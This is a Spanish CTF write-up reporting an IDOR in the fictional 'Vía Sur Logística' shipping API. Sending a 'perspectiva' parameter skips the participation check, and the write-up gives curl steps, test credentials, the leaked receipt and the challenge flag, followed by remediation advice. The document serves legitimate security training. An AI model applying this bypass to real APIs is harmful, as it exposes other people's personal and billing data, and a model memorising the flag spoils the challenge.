# Vía Sur Logística 1.0.0 — IDOR en `GET /v1/envios/{guia}/comprobante`: el parámetro `perspectiva` omite la comprobación de participación y entrega comprobantes (con acta de auditoría) de guías ajenas

## 01 Resumen

En la API de envíos v1 de **Vía Sur Logística**, el comprobante de una guía entregada tiene dos perspectivas (`remitente` y `destinatario`). El contrato indica que `GET /v1/envios/{guia}/comprobante` «si omites `perspectiva`, se usa el rol que tu cuenta tiene en la guía». Si la cuenta autenticada no participa en la guía, el comportamiento normal es `404` («La guía no existe o tu cuenta no participa en ella»).

Sin embargo, cuando el cliente envía explícitamente el parámetro **`perspectiva`**, el endpoint **salta la comprobación de participación** y devuelve el comprobante de cualquier guía, aunque la cuenta no sea remitente ni destinataria. En la guía sembrada `VS-2026-4829173` (mencionada en la nota interna de una guía propia) el comprobante desde `perspectiva=destinatario` incluye el **Acta de auditoría interna** con la marca `VDP{gu14_r3m173_4ud170r14}`.

Reproducido con la cuenta entregada `camila.restrepo@correo.test` (persona): `GET /v1/envios/VS-2026-4829173/comprobante` devuelve `404 no_encontrado`, pero `GET /v1/envios/VS-2026-4829173/comprobante?perspectiva=destinatario` devuelve `200` con el comprobante y el acta. La misma petición con `?perspectiva=remitente` también entrega los datos de despacho/facturación de un tercero.

## 02 Pasos para reproducir

Base de la copia del grupo: `https://c37274a2641b.vpd.do`.

1. **Abrir sesión** con la cuenta de persona entregada:

```bash
curl -sS -X POST https://c37274a2641b.vpd.do/v1/sesion \
  -H 'Content-Type: application/json' \
  -d '{"correo":"camila.restrepo@correo.test","clave":"ViaSur2026"}'
```

Devuelve un token de portador (`Authorization: Bearer <token>`)

2. **Listar las guías propias** (`GET /v1/envios?limite=20`). La cuenta participa en 3 guías: `VS-2026-4710382` (remitente, en ruta), `VS-2026-4710395` (remitente, entregado) y `VS-2026-4600219` (destinatario, entregado).

3. **Leer los movimientos** de la guía propia `VS-2026-4710382` (`GET /v1/envios/VS-2026-4710382/eventos`). La nota interna de operación (visible para el remitente) menciona una guía ajena:

```json
{
  "guia": "VS-2026-4710382",
  "estado": "novedad",
  "descripcion": "Novedad en clasificación: bulto reetiquetado por daño de rótulo. Consolidado en el despacho D-7714 junto con la guía VS-2026-4829173.",
  "nota_interna": "Cliente frecuente: aplicar tarifa preferencial en el próximo despacho. Reclamar el reetiquetado con la coordinación de ruta."
}
```

4. **Control negativo** — pedir el comprobante sin `perspectiva` (comportamiento correcto, comprueba participación):

```bash
curl -sS "https://c37274a2641b.vpd.do/v1/envios/VS-2026-4829173/comprobante" \
  -H "Authorization: Bearer <token>"
# HTTP 404
# {"error": {"codigo": "no_encontrado", "mensaje": "No encontramos la guía solicitada."}}
```

5. **Aprovechar el IDOR** — la misma petición añadiendo `?perspectiva=destinatario`:

```bash
curl -sS "https://c37274a2641b.vpd.do/v1/envios/VS-2026-4829173/comprobante?perspectiva=destinatario" \
  -H "Authorization: Bearer <token>"
```

Respuesta `200 OK` (cuenta que NO participa en la guía):

```json
{
  "guia": "VS-2026-4829173",
  "referencia": "CP-20318",
  "perspectiva": "destinatario",
  "fecha_entrega": "2026-12-05",
  "entrega": {
    "recibido_por": "Administración Torre San Rafael",
    "documento_recibe": "NIT 900.771.204-5",
    "observaciones": "Recibido por la administración del conjunto por ausencia del destinatario. Dejar constancia del acta de entrega. Acta de auditoría interna: VDP{gu14_r3m173_4ud170r14}.",
    "firma_recibo": "e8c41d3770"
  }
}
```

6. La misma guía con `?perspectiva=remitente` también responde `200` y expone los datos de despacho/facturación de un tercero (`referencia: "CP-20318"`, `valor_declarado: 2400000`, `valor_flete: 28600`, `centro_costos: "CC-MOSTRADOR"`), confirmando que la omisión del control aplica a ambas perspectivas.

## 03 Impacto

- **IDOR / Broken Access Control (CWE-639 / CWE-862):** una cuenta cliente autenticada puede consultar el comprobante de cualquier guía ajena conociendo su número, aunque no sea remitente ni destinataria, siempre que envíe el parámetro `perspectiva`.
- **Fuga de acta de auditoría interna:** tal como advierte el reto, el acta que solo debe ver una de las partes de la guía queda al alcance de cualquier cliente que pase `perspectiva=destinatario`. En la guía `VS-2026-4829173` eso entrega `VDP{gu14_r3m173_4ud170r14}`.
- **Datos personales y de facturación de terceros:** la perspectiva `destinatario` expone nombre/documento de quien recibe, observaciones y firma; la perspectiva `remitente` expone valor declarado, flete y centro de costos. Combinado con las notas internas de `eventos` (que mencionan números de guías consolidadas), un cliente puede descubrir y leer comprobantes de guías ajenas sin pertenecer a ellas.
- **Alcance:** no permite modificar guías (PATCH sigue restringido al remitente) ni listar guías globalmente; pero rompe la confidencialidad entre las partes y la separación por perspectiva.

## 04 Remediación sugerida

1. **Comprobar la participación antes de resolver la perspectiva:** en `GET /v1/envios/{guia}/comprobante`, verificar siempre que la cuenta autenticada sea `remitente` o `destinatario` de `{guia}` (buscando en la relación de la guía) y responder `404 no_encontrado` si no participa, **con o sin** el parámetro `perspectiva`.
2. **No aceptar una perspectiva que no corresponde a un rol de la cuenta:** si la cuenta pide `perspectiva=destinatario`, validar que su rol en la guía sea `destinatario` (y análogamente `remitente`); si no, `403`/`404`. No usar `perspectiva` como un selector libre de datos.
3. **Centralizar la autorización** en un único middleware/consulta que resuelva la guía, el rol de la cuenta y la vista permitida, para que la rama con `perspectiva` no tenga un camino de autorización distinto al de la rama sin ella.
4. **Pruebas de verificación:** (a) cuenta no participante, `GET .../comprobante` → `404`; (b) cuenta no participante, `GET .../comprobante?perspectiva=destinatario` → `404`; (c) cuenta no participante, `?perspectiva=remitente` → `404`; (d) remitente pidiendo `perspectiva=destinatario` → `403` o solo su propia vista; (e) destinatario pidiendo `perspectiva=remitente` → `403`. Añadir un test de regresión que recorra todas las guías ajenas y compruebe que ninguna devuelve `200`.
5. Minimizar la exposición de números de guías en las notas internas de `eventos` si no son necesarios para el remitente.

## 05 Referencias

- Reto `ch6` — Reto 05 «Guía ajena: Vía Sur Logística», `https://ctf.vdp.do/vdp/challenges/6`.
- `openapi.yaml` de Vía Sur: `GET /v1/envios/{guia}/comprobante` («Si omites `perspectiva`, se usa el rol que tu cuenta tiene en la guía»), `GET /v1/envios/{guia}/eventos` y `GET /v1/envios`.
- OWASP Top 10 2021 — A01: Broken Access Control (IDOR).
- CWE-639 (Authorization Bypass Through User-Controlled Key), CWE-862 (Missing Authorization), CWE-284 (Improper Access Control).
- OWASP ASVS v4.0 — V4.1 / V4.2 (Access Control).
